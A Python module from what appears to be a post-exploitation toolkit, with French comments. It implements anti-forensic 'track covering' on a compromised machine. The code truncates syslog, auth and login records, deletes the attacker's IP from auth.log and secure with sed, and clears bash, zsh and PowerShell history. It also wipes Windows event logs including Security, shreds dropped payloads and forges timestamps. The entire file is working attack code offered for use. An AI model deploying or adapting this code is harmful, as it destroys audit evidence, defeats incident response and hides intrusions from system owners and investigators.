"""
Module  : cover_tracks.py
Description : Effacement des traces post-exploitation — logs système, historique
              bash, fichiers droppés, timestamps. Génère un rapport des actions
              de nettoyage effectuées.
"""

import datetime
import re
import shlex
from typing import Dict, List, Any

try:
    from tool_style import ToolStyle
except ImportError:
    class ToolStyle:
        def notify_info(self, m):    print(f"[*] {m}")
        def notify_success(self, m): print(f"[+] {m}")
        def notify_warning(self, m): print(f"[!] {m}")
        def notify_error(self, m):   print(f"[-] {m}")
        def notify_found(self, m):   print(f"[>>] {m}")

from shell_session import ShellSession


class TracksCleaner:

    def __init__(self, session: ShellSession):
        self.session = session
        self.style   = ToolStyle()
        self._report: List[Dict] = []

    # ── Point d'entrée ──────────────────────────────────────────────────────
    def clean_all(self, platform: str = "linux", dropped_files: List[str] = None) -> List[Dict]:
        """Lance le nettoyage complet et retourne le rapport des actions."""
        self.style.notify_info("Démarrage de l'effacement des traces...")

        if platform == "linux":
            self._clean_linux_logs()
            self._clean_bash_history()
            self._clean_auth_logs()
            self._clean_wtmp_utmp()
        else:
            self._clean_windows_logs()
            self._clean_powershell_history()

        if dropped_files:
            self._clean_dropped_files(dropped_files)

        self._clean_ssh_known_hosts()

        self.style.notify_success(
            f"Nettoyage terminé — {len(self._report)} action(s) effectuée(s)."
        )
        return self._report

    # ── Linux : Logs système ─────────────────────────────────────────────────
    def _clean_linux_logs(self):
        log_files = [
            "/var/log/syslog",
            "/var/log/messages",
            "/var/log/kern.log",
            "/var/log/daemon.log",
            "/var/log/dpkg.log",
            "/var/log/apt/history.log",
        ]
        for log in log_files:
            # Truncate (plus discret que supprimer)
            out, err = self.session.exec(f"truncate -s 0 {log} 2>/dev/null && echo OK")
            self._record(
                action="truncate_log",
                target=log,
                ok="OK" in out,
                note="Fichier log vidé (truncate)",
            )

    # ── Linux : auth.log / secure ────────────────────────────────────────────
    def _clean_auth_logs(self):
        targets = ["/var/log/auth.log", "/var/log/secure"]
        ip = self.session.target or ""
        if not ip or ip in ("localhost", "127.0.0.1"):
            return
        # Échappe les métacaractères regex (points dans les IP, etc.)
        ip_re = re.escape(ip)
        # Délimiteur '#' à la place de '/' pour ne pas casser sed si jamais
        # la valeur contient un slash, et on quote l'argument complet pour le shell.
        sed_expr = shlex.quote(f"\\#{ip_re}#d")
        for t in targets:
            cmd = f"sed -i {sed_expr} {t} 2>/dev/null && echo OK"
            out, _ = self.session.exec(cmd)
            self._record(
                action="sed_auth_log",
                target=t,
                ok="OK" in out,
                note=f"Lignes contenant {ip} supprimées de {t}",
            )

    # ── Linux : wtmp / utmp / lastlog ────────────────────────────────────────
    def _clean_wtmp_utmp(self):
        """Efface les entrées de connexion (last, who, lastlog)."""
        for f in ["/var/log/wtmp", "/var/log/btmp", "/var/run/utmp"]:
            out, err = self.session.exec(f"truncate -s 0 {f} 2>/dev/null && echo OK")
            self._record("truncate_login_log", f, "OK" in out, "Historique connexions vidé")
        # lastlog
        out, err = self.session.exec(
            f"lastlog -u {self.session.username or 'root'} 2>/dev/null | head -2"
        )
        self._record("lastlog_check", "lastlog", True, f"Dernière connexion vérifiée : {out[:60]}")

    # ── Linux : Bash history ──────────────────────────────────────────────────
    def _clean_bash_history(self):
        cmds = [
            "history -c",                          # Vider l'historique en mémoire
            "export HISTSIZE=0",                   # Désactiver pour la session
            "export HISTFILE=/dev/null",           # Empêcher l'écriture
            "unset HISTFILE",
            "cat /dev/null > ~/.bash_history",     # Vider le fichier
            "rm -f ~/.bash_history",               # Supprimer
            "cat /dev/null > ~/.zsh_history 2>/dev/null",
        ]
        for cmd in cmds:
            out, err = self.session.exec(cmd)
        self._record("clear_bash_history", "~/.bash_history", True, "Historique bash vidé et désactivé")

    # ── Windows : Logs événements ────────────────────────────────────────────
    def _clean_windows_logs(self):
        event_logs = ["Application", "Security", "System", "Setup", "PowerShell"]
        for log in event_logs:
            cmd = f"wevtutil cl {log} 2>nul && echo OK"
            out, _ = self.session.exec(cmd)
            self._record("clear_event_log", log, "OK" in out, f"Journal {log} vidé")

    def _clean_powershell_history(self):
        path = "%APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt"
        cmd  = f'del /f /q "{path}" 2>nul && echo OK'
        out, _ = self.session.exec(cmd)
        self._record("clear_ps_history", path, "OK" in out, "Historique PowerShell supprimé")

    # ── Fichiers droppés ─────────────────────────────────────────────────────
    def _clean_dropped_files(self, files: List[str]):
        """Supprime les fichiers déposés sur la cible (payloads, scripts, etc.)."""
        for path in files:
            # shred si dispo, sinon rm
            cmd = (
                f"shred -u -z {path} 2>/dev/null || "
                f"rm -f {path} 2>/dev/null && echo OK"
            )
            out, err = self.session.exec(cmd)
            ok = "OK" in out or not err
            self._record("delete_file", path, ok, f"Fichier droppé supprimé : {path}")

    # ── SSH known_hosts ───────────────────────────────────────────────────────
    def _clean_ssh_known_hosts(self):
        """Supprime l'entrée de la cible dans ~/.ssh/known_hosts local."""
        target = self.session.target
        cmd = f"ssh-keygen -R {target} 2>/dev/null && echo OK"
        out, _ = self.session.exec(cmd)
        self._record(
            "clean_known_hosts",
            "~/.ssh/known_hosts",
            "OK" in out,
            f"Entrée {target} supprimée de known_hosts",
        )

    # ── Restauration de timestamps ────────────────────────────────────────────
    def restore_timestamps(self, file_path: str, reference_file: str = "/etc/hostname"):
        """Restaure atime/mtime d'un fichier depuis un fichier de référence."""
        cmd = f"touch -r {reference_file} {file_path} 2>/dev/null && echo OK"
        out, _ = self.session.exec(cmd)
        self._record(
            "restore_timestamp",
            file_path,
            "OK" in out,
            f"Timestamps restaurés depuis {reference_file}",
        )

    # ── Rapport interne ───────────────────────────────────────────────────────
    def _record(self, action: str, target: str, ok: bool, note: str):
        self._report.append({
            "action":    action,
            "target":    target,
            "success":   ok,
            "note":      note,
            "timestamp": datetime.datetime.now().isoformat(),
        })
        if ok:
            self.style.notify_success(f"  {action} : {target[:50]}")
        else:
            self.style.notify_warning(f"  {action} ÉCHEC : {target[:50]}")

    # ── Affichage ────────────────────────────────────────────────────────────
    def display_report(self):
        success = sum(1 for r in self._report if r["success"])
        failed  = len(self._report) - success
        print(f"\n{'='*60}")
        print(f"  RAPPORT NETTOYAGE — {success} ok / {failed} échoué(s)")
        print(f"{'='*60}")
        for r in self._report:
            status = "[OK]  " if r["success"] else "[FAIL]"
            print(f"  {status} {r['action']:30s} {r['target'][:35]}")
        print()
